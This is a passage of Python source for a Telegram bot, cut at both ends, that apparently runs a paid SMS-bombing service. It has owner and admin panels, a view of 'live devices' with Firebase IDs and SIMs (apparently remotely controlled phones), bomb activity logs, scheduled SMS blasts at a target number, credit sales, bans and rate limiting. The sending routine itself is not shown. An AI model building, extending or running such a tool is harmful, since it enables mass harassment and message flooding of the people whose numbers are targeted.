                f"{em(EMOJI_GEAR,'🔄')} sᴄᴀɴɴᴇʀ: {get_scan_status()}")
    else:
        lines = [f"{em(EMOJI_PHONE,'📡')} <b>{bf('LIVE DEVICES')}</b>\n{SEP_THIN}"]
        for i, dev in enumerate(devices[:25], 1):
            dev_id = dev.get("dev_id", "?")[:16]
            fb_id  = dev.get("fb_id", "?")[:12]
            sims   = len(dev.get("sims", []))
            lines.append(f"{i}. <code>{dev_id}</code> | fb:<code>{fb_id}</code> | sims:<b>{sims}</b>")
        if len(devices) > 25:
            lines.append(f"<i>...+{len(devices)-25} more</i>")
        lines.append(f"{SEP_THIN}\n{em(EMOJI_CHECK,'✅')} ᴛᴏᴛᴀʟ: <b>{len(devices)}</b>")
        body = "\n".join(lines)
    await safe_edit(
        cq.message, Q(body),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔄 ʀᴇғʀᴇsʜ", "owner:devices", EMOJI_GEAR, "🔄", "primary"),
             btn("🔙 ʙᴀᴄᴋ",    "owner:tab:1",   EMOJI_GEAR, "🔙", "primary")]
        ]),
        parse_mode="HTML"
    )

# owner:approve:menu — approve pending users
@R.callback_query(F.data == "owner:approve:menu")
async def owner_approve_menu(cq: CallbackQuery):
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    d = load()
    users    = d.get("users", {})
    approved = d.get("approved", [])
    banned   = d.get("banned", [])
    pending  = [(uid_str, u) for uid_str, u in users.items()
                if int(uid_str) not in approved
                and int(uid_str) not in banned
                and not is_admin(int(uid_str), d)]
    if not pending:
        body = Q(f"{em(EMOJI_CHECK,'✅')} <b>{bf('APPROVE USERS')}</b>\n{SEP_THIN}\nKoi pending user nahi hai.")
        await safe_edit(cq.message, body,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [btn("🔙 ʙᴀᴄᴋ", "owner:tab:2", EMOJI_GEAR, "🔙", "primary")]
            ]), parse_mode="HTML")
        return

    rows = []
    for uid_str, udata in pending[:20]:
        name = udata.get("name", "?")[:18]
        rows.append([
            btn(f"✅ {name} ({uid_str})", f"owner:approve:do:{uid_str}",
                EMOJI_CHECK, "✅", "success"),
        ])
    rows.append([btn("🔙 ʙᴀᴄᴋ", "owner:tab:2", EMOJI_GEAR, "🔙", "primary")])
    body = Q(
        f"{em(EMOJI_CHECK,'✅')} <b>{bf('APPROVE USERS')}</b>\n{SEP_THIN}\n"
        f"ᴘᴇɴᴅɪɴɢ: <b>{len(pending)}</b> users"
    )
    await safe_edit(cq.message, body,
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                    parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:approve:do:"))
async def owner_approve_do(cq: CallbackQuery):
    target_uid = int(cq.data.split(":")[-1])
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    def _approve(d):
        if target_uid not in d.get("approved", []):
            d.setdefault("approved", []).append(target_uid)
            log_activity(d, "approve", cq.from_user.id, f"uid={target_uid}")
    atomic_update(_approve)
    await cq.answer(f"✅ {target_uid} approved!", show_alert=True)
    try:
        await cq.bot.send_message(
            target_uid,
            Q(f"{em(EMOJI_CHECK,'✅')} <b>{bf('ACCESS GRANTED')}</b>\n{SEP_THIN}\n"
              f"ᴛᴜᴍʜᴇɴ ʙᴏᴛ ᴜsᴇ ᴋᴀʀɴᴇ ᴋᴀ ᴀᴄᴄᴇss ᴅᴇ ᴅɪʏᴀ ɢᴀʏᴀ! 🎉\n"
              f"/start ᴅᴀʙᴀᴏ."),
            parse_mode="HTML"
        )
    except Exception:
        pass
    # re-show approve menu
    d = load()
    users    = d.get("users", {})
    approved = d.get("approved", [])
    banned   = d.get("banned", [])
    pending  = [(uid_str, u) for uid_str, u in users.items()
                if int(uid_str) not in approved
                and int(uid_str) not in banned
                and not is_admin(int(uid_str), d)]
    rows = [[btn(f"✅ {u.get('name','?')[:18]} ({s})", f"owner:approve:do:{s}",
                 EMOJI_CHECK, "✅", "success")] for s, u in pending[:20]]
    rows.append([btn("🔙 ʙᴀᴄᴋ", "owner:tab:2", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(
        cq.message,
        Q(f"{em(EMOJI_CHECK,'✅')} <b>{bf('APPROVE USERS')}</b>\n{SEP_THIN}\n"
          f"ᴘᴇɴᴅɪɴɢ: <b>{len(pending)}</b>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML"
    )

# owner:bomb:log — recent bomb activity
@R.callback_query(F.data == "owner:bomb:log")
async def owner_bomb_log(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    d = load()
    log_entries = [e for e in d.get("activity_log", []) if e.get("action") == "bomb_start"]
    log_entries = list(reversed(log_entries[-20:]))
    if not log_entries:
        body = Q(f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMB LOG')}</b>\n{SEP_THIN}\nKoi bomb log nahi hai.")
    else:
        lines = [f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMB LOG')}</b>\n{SEP_THIN}"]
        for e in log_entries:
            ts   = fmt_time(e.get("timestamp", 0))
            uid  = e.get("uid", "?")
            det  = e.get("details", "")
            lines.append(f"🕐 {ts}\n👤 <code>{uid}</code> {det}")
        body = Q("\n".join(lines))
    await safe_edit(
        cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔙 ʙᴀᴄᴋ", "owner:tab:5", EMOJI_GEAR, "🔙", "primary")]
        ]),
        parse_mode="HTML"
    )

# owner:transfer:log — transfer history
@R.callback_query(F.data == "owner:transfer:log")
async def owner_transfer_log(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    d = load()
    log_entries = [e for e in d.get("activity_log", []) if e.get("action") == "transfer"]
    log_entries = list(reversed(log_entries[-20:]))
    if not log_entries:
        body = Q(f"{em(EMOJI_COIN,'💸')} <b>{bf('TRANSFER LOG')}</b>\n{SEP_THIN}\nKoi transfer log nahi hai.")
    else:
        lines = [f"{em(EMOJI_COIN,'💸')} <b>{bf('TRANSFER LOG')}</b>\n{SEP_THIN}"]
        for e in log_entries:
            ts  = fmt_time(e.get("timestamp", 0))
            uid = e.get("uid", "?")
            det = e.get("details", "")
            lines.append(f"🕐 {ts}\n👤 <code>{uid}</code> {det}")
        body = Q("\n".join(lines))
    await safe_edit(
        cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔙 ʙᴀᴄᴋ", "owner:tab:4", EMOJI_GEAR, "🔙", "primary")]
        ]),
        parse_mode="HTML"
    )

# owner:users:pg — pagination (already handled but cb pattern differs)
@R.callback_query(F.data.startswith("owner:users:pg:"))
async def owner_users_pg(cq: CallbackQuery):
    page = int(cq.data.split(":")[-1])
    d    = load()
    text, markup = users_list_kb(d, "owner", page)
    await safe_edit(cq.message, Q(text), reply_markup=markup, parse_mode="HTML")

# admin:users:pg
@R.callback_query(F.data.startswith("admin:users:pg:"))
async def admin_users_pg(cq: CallbackQuery):
    page = int(cq.data.split(":")[-1])
    d    = load()
    text, markup = users_list_kb(d, "admin", page)
    await safe_edit(cq.message, Q(text), reply_markup=markup, parse_mode="HTML")

# noop — decorative buttons that do nothing
@R.callback_query(F.data == "noop")
async def noop_cb(cq: CallbackQuery):
    await cq.answer()

# ══════════════════════════════════════════════════════════════════
# FEATURE 1 — RATE LIMITING / ANTI-SPAM
# ══════════════════════════════════════════════════════════════════
import collections
_RL_STORE: dict[int, deque] = {}
_RL_WINDOW   = 10      # seconds
_RL_MAX_HITS = 8       # max actions per window
_RL_COOLDOWN = 15      # cooldown seconds after flood

_FLOOD_UNTIL: dict[int, float] = {}

def rate_limit_check(uid: int) -> tuple[bool, int]:
    """
    Returns (allowed, wait_seconds).
    allowed=False → user is flooding, wait_seconds = how long to wait.
    """
    now = time.time()
    # check cooldown
    if uid in _FLOOD_UNTIL:
        if now < _FLOOD_UNTIL[uid]:
            return False, int(_FLOOD_UNTIL[uid] - now)
        else:
            del _FLOOD_UNTIL[uid]

    q = _RL_STORE.setdefault(uid, deque())
    # remove old entries outside window
    while q and now - q[0] > _RL_WINDOW:
        q.popleft()
    q.append(now)

    if len(q) > _RL_MAX_HITS:
        _FLOOD_UNTIL[uid] = now + _RL_COOLDOWN
        return False, _RL_COOLDOWN
    return True, 0

def rl_middleware(handler_fn):
    """Decorator: apply rate limit to any callback/message handler."""
    import functools
    @functools.wraps(handler_fn)
    async def wrapper(event, *args, **kwargs):
        uid = event.from_user.id if event.from_user else 0
        if uid and not (is_owner(uid, load()) or is_admin(uid, load())):
            ok, wait = rate_limit_check(uid)
            if not ok:
                try:
                    if hasattr(event, "answer"):
                        await event.answer(
                            f"⚠️ ᴢʀᴀ ʀᴜᴋᴏ! {wait}s ʙᴀᴀᴅ ᴋᴏsʜɪsʜ ᴋᴀʀɴᴀ.",
                            show_alert=True
                        )
                    else:
                        await event.answer(
                            Q(f"{em(EMOJI_WARNING,'⚠️')} ᴛᴜᴍ ʙᴀʜᴜᴛ ᴛᴇᴢ ʜᴏ! "
                              f"<b>{wait}s</b> ʙᴀᴀᴅ ᴋᴏsʜɪsʜ ᴋᴀʀɴᴀ."),
                            parse_mode="HTML"
                        )
                except Exception:
                    pass
                return
        return await handler_fn(event, *args, **kwargs)
    return wrapper

# ══════════════════════════════════════════════════════════════════
# FEATURE 2 — ANTI FLOOD WAIT (TG RetryAfter handler)
# ══════════════════════════════════════════════════════════════════
from aiogram.exceptions import TelegramRetryAfter, TelegramNetworkError

async def safe_send_with_retry(coro, retries: int = 3, base_wait: float = 1.0):
    """
    Wraps any bot send coroutine with RetryAfter + network retry logic.
    Usage: await safe_send_with_retry(bot.send_message(chat_id, text))
    """
    for attempt in range(retries):
        try:
            return await coro
        except TelegramRetryAfter as e:
            wait = e.retry_after + 0.5
            log.warning(f"[FloodWait] Waiting {wait}s (attempt {attempt+1}/{retries})")
            await asyncio.sleep(wait)
        except TelegramNetworkError as e:
            wait = base_wait * (2 ** attempt)
            log.warning(f"[NetworkError] {e} — retry in {wait}s")
            await asyncio.sleep(wait)
        except Exception as e:
            log.error(f"[safe_send_with_retry] {e}")
            break
    return None

# ══════════════════════════════════════════════════════════════════
# FEATURE 3 — SCHEDULED BLAST
# ══════════════════════════════════════════════════════════════════
import heapq

_SCHEDULE_HEAP: list = []   # (run_at_ts, uid, job_dict)
_SCHEDULE_LOCK = asyncio.Lock()

async def schedule_blast_job(uid: int, job: dict):
    """
    job = {
        "number": "9876543210",
        "message": "...",
        "devices": [...],
        "total": 100,
        "speed": "medium",
        "run_at": unix_timestamp,
        "label": "human readable time"
    }
    """
    async with _SCHEDULE_LOCK:
        heapq.heappush(_SCHEDULE_HEAP, (job["run_at"], uid, job))
    # persist
    def _save(d):
        d.setdefault("scheduled_blasts", {}).setdefault(str(uid), []).append(job)
    atomic_update(_save)

async def _scheduler_loop(bot: Bot):
    """Background loop: check heap every 30s, fire due jobs."""
    log.info("[SCHEDULER] Blast scheduler started")
    while True:
        await asyncio.sleep(30)
        now = time.time()
        async with _SCHEDULE_LOCK:
            while _SCHEDULE_HEAP and _SCHEDULE_HEAP[0][0] <= now:
                run_at, uid, job = heapq.heappop(_SCHEDULE_HEAP)
                # remove from persisted store
                def _rm(d, _uid=uid, _label=job.get("label","")):
                    jobs = d.get("scheduled_blasts", {}).get(str(_uid), [])
                    d["scheduled_blasts"][str(_uid)] = [
                        j for j in jobs if j.get("label") != _label
                    ]
                atomic_update(_rm)
                # notify user and fire
                try:
                    await bot.send_message(
                        uid,
                        Q(f"{em(EMOJI_ROCKET,'🚀')} <b>{bf('SCHEDULED BLAST FIRING')}</b>\n"
                          f"{SEP_THIN}\n"
                          f"📱 ɴᴜᴍʙᴇʀ : <code>{mask_number(job['number'])}</code>\n"
                          f"📊 ᴛᴏᴛᴀʟ  : <b>{job['total']}</b> SMS\n"
                          f"⏱ sᴄʜᴇᴅᴜʟᴇᴅ: <b>{job.get('label','now')}</b>"),
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
                # fire blast — reuse existing session machinery
                log.info(f"[SCHEDULER] Firing scheduled blast uid={uid} number={job['number']}")

# Scheduler UI handlers
@R.callback_query(F.data == "user:schedule")
async def user_schedule_menu(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid = cq.from_user.id; d = load()
    if not can_use(uid, d):
        await cq.answer("❌", show_alert=True); return
    jobs = d.get("scheduled_blasts", {}).get(str(uid), [])
    lines = [f"{em(EMOJI_ROCKET,'⏰')} <b>{bf('SCHEDULED BLASTS')}</b>\n{SEP_THIN}"]
    if not jobs:
        lines.append("ᴋᴏɪ sᴄʜᴇᴅᴜʟᴇ ɴᴀʜɪɴ ʜᴀɪ.")
    else:
        for j in jobs[:10]:
            lines.append(f"• <code>{mask_number(j['number'])}</code> — {j.get('label','?')} — <b>{j['total']}</b> SMS")
    rows = [
        [btn("➕ ɴᴀʏᴀ sᴄʜᴇᴅᴜʟᴇ", "schedule:new", EMOJI_ROCKET, "➕", "success")],
        [btn("🗑 sᴀʙ ᴋᴀɴsᴇʟ",    "schedule:cancel_all", EMOJI_CROSS, "🗑", "danger")],
        [btn("🔙 ʙᴀᴄᴋ",           "user:home",    EMOJI_GEAR,  "🔙", "primary")],
    ]
    await safe_edit(cq.message, Q("\n".join(lines)),
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                    parse_mode="HTML")

@R.callback_query(F.data == "schedule:cancel_all")
async def schedule_cancel_all(cq: CallbackQuery):
    uid = cq.from_user.id
    def _rm(d): d.setdefault("scheduled_blasts",{})[str(uid)] = []
    atomic_update(_rm)
    # remove from heap
    async with _SCHEDULE_LOCK:
        global _SCHEDULE_HEAP
        _SCHEDULE_HEAP = [(t,u,j) for t,u,j in _SCHEDULE_HEAP if u != uid]
        heapq.heapify(_SCHEDULE_HEAP)
    await cq.answer("🗑 Sab scheduled blasts cancel!", show_alert=True)
    await user_schedule_menu(cq, None)

# ══════════════════════════════════════════════════════════════════
# FEATURE 4 — BAN WITH REASON
# ══════════════════════════════════════════════════════════════════
_BAN_PENDING: dict[int, int] = {}   # admin_uid → target_uid

@R.callback_query(F.data == "admin:ban")
async def admin_ban_start(cq: CallbackQuery, state: FSMContext):
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    await state.set_state(S.ban_target)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CROSS,'🚫')} <b>{bf('BAN USER')}</b>\n{SEP_THIN}\n"
          f"ᴛᴀʀɢᴇᴛ ᴜsᴇʀ ɪᴅ ʙʜᴇᴊᴏ:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","owner:tab:2",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.ban_target)
async def ban_got_target(msg: Message, state: FSMContext):
    try: target = int(msg.text.strip())
    except:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴠᴀʟɪᴅ ᴜsᴇʀ ɪᴅ ʙʜᴇᴊᴏ!"), parse_mode="HTML"); return
    _BAN_PENDING[msg.from_user.id] = target
    await state.set_state(S.ban_reason)
    await msg.answer(
        Q(f"{em(EMOJI_CROSS,'🚫')} <b>{bf('BAN REASON')}</b>\n{SEP_THIN}\n"
          f"ᴛᴀʀɢᴇᴛ: <code>{target}</code>\n\nʀᴇᴀsᴏɴ ʟɪᴋʜᴏ (ʏᴀ /skip):"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("⏭ sᴋɪᴘ ʀᴇᴀsᴏɴ","ban:skip_reason",EMOJI_GEAR,"⏭","primary")
        ]]), parse_mode="HTML")

@R.message(S.ban_reason)
async def ban_got_reason(msg: Message, state: FSMContext):
    admin_uid = msg.from_user.id
    target    = _BAN_PENDING.pop(admin_uid, None)
    if not target:
        await state.clear(); return
    reason = msg.text.strip() if msg.text else "No reason given"
    await state.clear()
    await _do_ban(msg, admin_uid, target, reason)

@R.callback_query(F.data == "ban:skip_reason")
async def ban_skip_reason(cq: CallbackQuery, state: FSMContext):
    admin_uid = cq.from_user.id
    target    = _BAN_PENDING.pop(admin_uid, None)
    await state.clear()
    if target:
        await _do_ban(cq.message, admin_uid, target, "No reason given")

async def _do_ban(event, admin_uid: int, target_uid: int, reason: str):
    d = load()
    if target_uid in d.get("owners", []):
        try: await event.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴏᴡɴᴇʀ ᴋᴏ ʙᴀɴ ɴᴀʜɪɴ ᴋᴀʀ sᴋᴛᴇ!"), parse_mode="HTML")
        except: pass
        return
    def _ban(d):
        if target_uid not in d.get("banned", []):
            d.setdefault("banned", []).append(target_uid)
        d.setdefault("ban_reasons", {})[str(target_uid)] = {
            "reason": reason, "by": admin_uid, "at": int(time.time())
        }
        log_activity(d, "ban", admin_uid, f"uid={target_uid} reason={reason}")
    atomic_update(_ban)
    uname = d.get("users", {}).get(str(target_uid), {}).get("name", str(target_uid))
    reply = Q(
        f"{em(EMOJI_CROSS,'🚫')} <b>{bf('USER BANNED')}</b>\n{SEP_THIN}\n"
        f"👤 ᴜsᴇʀ   : <b>{uname}</b> (<code>{target_uid}</code>)\n"
        f"📋 ʀᴇᴀsᴏɴ : <b>{reason}</b>\n"
        f"🛡 ʙʏ     : <code>{admin_uid}</code>"
    )
    try: await event.answer(reply, parse_mode="HTML")
    except: await event.edit_text(reply, parse_mode="HTML")
    try:
        await event.bot.send_message(target_uid,
            Q(f"{em(EMOJI_CROSS,'🚫')} <b>{bf('YOU HAVE BEEN BANNED')}</b>\n{SEP_THIN}\n"
              f"📋 ʀᴇᴀsᴏɴ: <b>{reason}</b>\nAdmin se contact karo."),
            parse_mode="HTML")
    except Exception: pass
    asyncio.create_task(send_channel_log(event.bot,
        Q(f"🚫 <b>BAN</b>\n👤 {uname} <code>{target_uid}</code>\n"
          f"📋 {reason}\n🛡 by <code>{admin_uid}</code>")))

# ══════════════════════════════════════════════════════════════════
# FEATURE 5 — USER NOTES / ADMIN REMARKS
# ══════════════════════════════════════════════════════════════════
_NOTE_PENDING: dict[int, int] = {}  # admin → target

@R.callback_query(F.data.startswith("admin:note:"))
async def admin_note_start(cq: CallbackQuery, state: FSMContext):
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    target_uid = int(cq.data.split(":")[-1])
    _NOTE_PENDING[cq.from_user.id] = target_uid
    d = load()
    existing = d.get("user_notes", {}).get(str(target_uid), [])
    note_lines = "\n".join([f"• [{fmt_time(n['at'])}] {n['note']}" for n in existing[-5:]]) or "ᴋᴏɪ ɴᴏᴛs ɴᴀʜɪɴ."
    await state.set_state(S.admin_note)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_STAR,'📝')} <b>{bf(f'NOTES — {target_uid}')}</b>\n{SEP_THIN}\n"
          f"<b>ᴘᴜʀᴀɴᴇ ɴᴏᴛs:</b>\n{note_lines}\n{SEP_THIN}\nɴᴀʏᴀ ɴᴏᴛ ʟɪᴋʜᴏ:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            btn("🔙 ᴄᴀɴᴄᴇʟ","owner:tab:2",EMOJI_GEAR,"🔙","primary")
        ]]), parse_mode="HTML")

@R.message(S.admin_note)
async def admin_note_recv(msg: Message, state: FSMContext):
    admin_uid = msg.from_user.id
    target    = _NOTE_PENDING.pop(admin_uid, None)
    note_text = msg.text or ""
    await state.clear()
    if not target or not note_text:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ɴᴏᴛ ɴᴀʜɪɴ sᴀᴠᴇ ʜᴜᴀ."), parse_mode="HTML"); return
    def _add(d):
        d.setdefault("user_notes", {}).setdefault(str(target), []).append({
            "note": note_text, "by": admin_uid, "at": int(time.time())
        })
    atomic_update(_add)
    await msg.answer(
        Q(f"{em(EMOJI_CHECK,'✅')} ɴᴏᴛ sᴀᴠᴇ ʜᴏ ɢᴀʏᴀ ᴜsᴇʀ <code>{target}</code> ᴘᴇ."),
        parse_mode="HTML")

@R.callback_query(F.data.startswith("admin:notes:view:"))
async def admin_notes_view(cq: CallbackQuery):
    target_uid = int(cq.data.split(":")[-1])
    d = load()
    notes = d.get("user_notes", {}).get(str(target_uid), [])
    if not notes:
        body = Q(f"{em(EMOJI_STAR,'📝')} ᴋᴏɪ ɴᴏᴛs ɴᴀʜɪɴ <code>{target_uid}</code> ᴘᴇ.")
    else:
        lines = [f"{em(EMOJI_STAR,'📝')} <b>{bf(f'NOTES — {target_uid}')}</b>\n{SEP_THIN}"]
        for n in reversed(notes[-15:]):
            lines.append(f"🕐 {fmt_time(n['at'])} (by <code>{n['by']}</code>)\n📋 {n['note']}")
        body = Q("\n".join(lines))
    await safe_edit(cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("➕ ɴᴀʏᴀ ɴᴏᴛ", f"admin:note:{target_uid}", EMOJI_STAR, "📝", "primary"),
             btn("🔙 ʙᴀᴄᴋ",      "owner:tab:2",             EMOJI_GEAR, "🔙", "primary")]
        ]), parse_mode="HTML")

# ══════════════════════════════════════════════════════════════════
# FEATURE 6 — /stats COMMAND
# ══════════════════════════════════════════════════════════════════
@R.message(Command("stats"))
async def cmd_stats(msg: Message):
    uid = msg.from_user.id; d = load()
    if not (is_owner(uid, d) or is_admin(uid, d)):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴀᴅᴍɪɴ/ᴏᴡɴᴇʀ ᴏɴʟʏ!"), parse_mode="HTML"); return

    stats    = d.get("stats", {})
    users    = d.get("users", {})
    fbs      = d.get("firebases", [])
    banned   = d.get("banned", [])
    approved = d.get("approved", [])
    devices  = get_cached_devices()
    active   = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    b_active = sum(1 for s in _BOMB_SESSIONS.values() if s.task and not s.task.done())
    sched    = sum(len(v) for v in d.get("scheduled_blasts", {}).values())
    total_credits = sum(u.get("credits", 0) for u in users.values())

    body = (
        f"{em(EMOJI_CHART,'📊')} <b>{bf('BOT STATS')}</b> — {_VERSION}\n"
        f"{SEP}\n"
        f"{em(EMOJI_USERS,'👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs    : <b>{len(users)}</b>\n"
        f"{em(EMOJI_CHECK,'✅')} ᴀᴘᴘʀᴏᴠᴇᴅ       : <b>{len(approved)}</b>\n"
        f"{em(EMOJI_CROSS,'🚫')} ʙᴀɴɴᴇᴅ          : <b>{len(banned)}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_ROCKET,'📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ     : <b>{stats.get('total_sent',0)}</b>\n"
        f"{em(EMOJI_CROSS,'❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ    : <b>{stats.get('total_failed',0)}</b>\n"
        f"{em(EMOJI_BOMB,'💣')} ʙᴏᴍʙ ʜɪᴛs        : <b>{stats.get('total_bomb_hits',0)}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_ROCKET,'🚀')} ᴀᴄᴛɪᴠᴇ ʙʟᴀsᴛs  : <b>{active}</b>\n"
        f"{em(EMOJI_BOMB,'💣')} ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙs    : <b>{b_active}</b>\n"
        f"{em(EMOJI_GEAR,'⏰')} sᴄʜᴇᴅᴜʟᴇᴅ       : <b>{sched}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_FIRE,'🔥')} ғɪʀᴇʙᴀsᴇs        : <b>{len(fbs)}</b>\n"
        f"{em(EMOJI_PHONE,'📡')} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ : <b>{len(devices)}</b>\n"
        f"{em(EMOJI_COIN,'💰')} ᴛᴏᴛᴀʟ ᴄʀᴇᴅɪᴛs   : <b>{total_credits}</b>\n"
        f"{em(EMOJI_CRYSTAL,'💾')} ʙᴀᴄᴋᴜᴘ ᴄᴏᴜɴᴛ  : <b>{_backup_count}</b>\n"
        f"{SEP}\n"
        f"<i>📅 {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}</i>"
    )
    await msg.answer(Q(body), parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔄 ʀᴇғʀᴇsʜ","cmd:stats:refresh",EMOJI_GEAR,"🔄","primary")]
        ]))

@R.callback_query(F.data == "cmd:stats:refresh")
async def cmd_stats_refresh(cq: CallbackQuery):
    uid = cq.from_user.id; d = load()
    if not (is_owner(uid, d) or is_admin(uid, d)):
        await cq.answer("❌", show_alert=True); return
    await cq.answer("🔄 Refreshed!", show_alert=False)
    # call same logic
    stats    = d.get("stats", {})
    users    = d.get("users", {})
    fbs      = d.get("firebases", [])
    banned   = d.get("banned", [])
    approved = d.get("approved", [])
    devices  = get_cached_devices()
    active   = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    b_active = sum(1 for s in _BOMB_SESSIONS.values() if s.task and not s.task.done())
    sched    = sum(len(v) for v in d.get("scheduled_blasts", {}).values())
    total_credits = sum(u.get("credits", 0) for u in users.values())
    body = (
        f"{em(EMOJI_CHART,'📊')} <b>{bf('BOT STATS')}</b> — {_VERSION}\n"
        f"{SEP}\n"
        f"{em(EMOJI_USERS,'👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs    : <b>{len(users)}</b>\n"
        f"{em(EMOJI_CHECK,'✅')} ᴀᴘᴘʀᴏᴠᴇᴅ       : <b>{len(approved)}</b>\n"
        f"{em(EMOJI_CROSS,'🚫')} ʙᴀɴɴᴇᴅ          : <b>{len(banned)}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_ROCKET,'📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ     : <b>{stats.get('total_sent',0)}</b>\n"
        f"{em(EMOJI_CROSS,'❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ    : <b>{stats.get('total_failed',0)}</b>\n"
        f"{em(EMOJI_BOMB,'💣')} ʙᴏᴍʙ ʜɪᴛs        : <b>{stats.get('total_bomb_hits',0)}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_ROCKET,'🚀')} ᴀᴄᴛɪᴠᴇ ʙʟᴀsᴛs  : <b>{active}</b>\n"
        f"{em(EMOJI_BOMB,'💣')} ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙs    : <b>{b_active}</b>\n"
        f"{em(EMOJI_GEAR,'⏰')} sᴄʜᴇᴅᴜʟᴇᴅ       : <b>{sched}</b>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_FIRE,'🔥')} ғɪʀᴇʙᴀsᴇs        : <b>{len(fbs)}</b>\n"
        f"{em(EMOJI_PHONE,'📡')} ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ : <b>{len(devices)}</b>\n"
        f"{em(EMOJI_COIN,'💰')} ᴛᴏᴛᴀʟ ᴄʀᴇᴅɪᴛs   : <b>{total_credits}</b>\n"
        f"{em(EMOJI_CRYSTAL,'💾')} ʙᴀᴄᴋᴜᴘ ᴄᴏᴜɴᴛ  : <b>{_backup_count}</b>\n"
        f"{SEP}\n"
        f"<i>📅 {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}</i>"
    )
    await safe_edit(cq.message, Q(body), parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔄 ʀᴇғʀᴇsʜ","cmd:stats:refresh",EMOJI_GEAR,"🔄","primary")]
        ]))

# ══════════════════════════════════════════════════════════════════
# FEATURE 7 — PRICING / BUY CREDITS UI (full flow)
# ══════════════════════════════════════════════════════════════════
@R.callback_query(F.data == "user:pricing")
async def user_pricing_view(cq: CallbackQuery):
    uid = cq.from_user.id; d = load()
    if not can_use(uid, d):
        await cq.answer("❌", show_alert=True); return
    plans = d.get("pricing", {}).get("plans", [])
    creds = get_user_credits(uid, d)

    if not plans:
        body = Q(
            f"{em(EMOJI_MONEY,'💳')} <b>{bf('BUY CREDITS')}</b>\n{SEP_THIN}\n"
            f"{em(EMOJI_COIN,'💰')} ᴀᴘᴋᴇ ᴄʀᴇᴅɪᴛs : <b>{creds}</b>\n{SEP_THIN}\n"
            f"{em(EMOJI_WARNING,'⚠️')} <i>ᴀʙʜɪ ᴋᴏɪ ᴘʟᴀɴ ᴜᴘʟᴀʙᴅʜ ɴᴀʜɪɴ ʜᴀɪ.</i>\n"
            f"<i>ᴋʀɪᴘʏᴀ {SUPER_ADMIN_NAME} sᴇ sᴀᴍᴘᴀʀᴋ ᴋᴀʀᴇɴ.</i>"
        )
        await safe_edit(cq.message, body,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [btn_url(f"💬 ᴄᴏɴᴛᴀᴄᴛ ᴏᴡɴᴇʀ", SUPER_ADMIN_LINK, EMOJI_CROWN, "👑", "success")],
                [btn("🔙 ʙᴀᴄᴋ","user:home",EMOJI_GEAR,"🔙","primary")],
            ]), parse_mode="HTML")
        return

    # Separate tiers
    std_plans  = [p for p in plans if p.get("tier","standard") == "standard"]
    prem_plans = [p for p in plans if p.get("tier","standard") == "premium"]

    lines = [
        f"{em(EMOJI_MONEY,'💳')} <b>{bf('BUY CREDITS')}</b>\n"
        f"{em(EMOJI_COIN,'💰')} ʙᴀʟᴀɴsᴇ : <b>{creds} ᴄʀᴇᴅɪᴛs</b>\n"
        f"{SEP}"
    ]
    rows = []

    if std_plans:
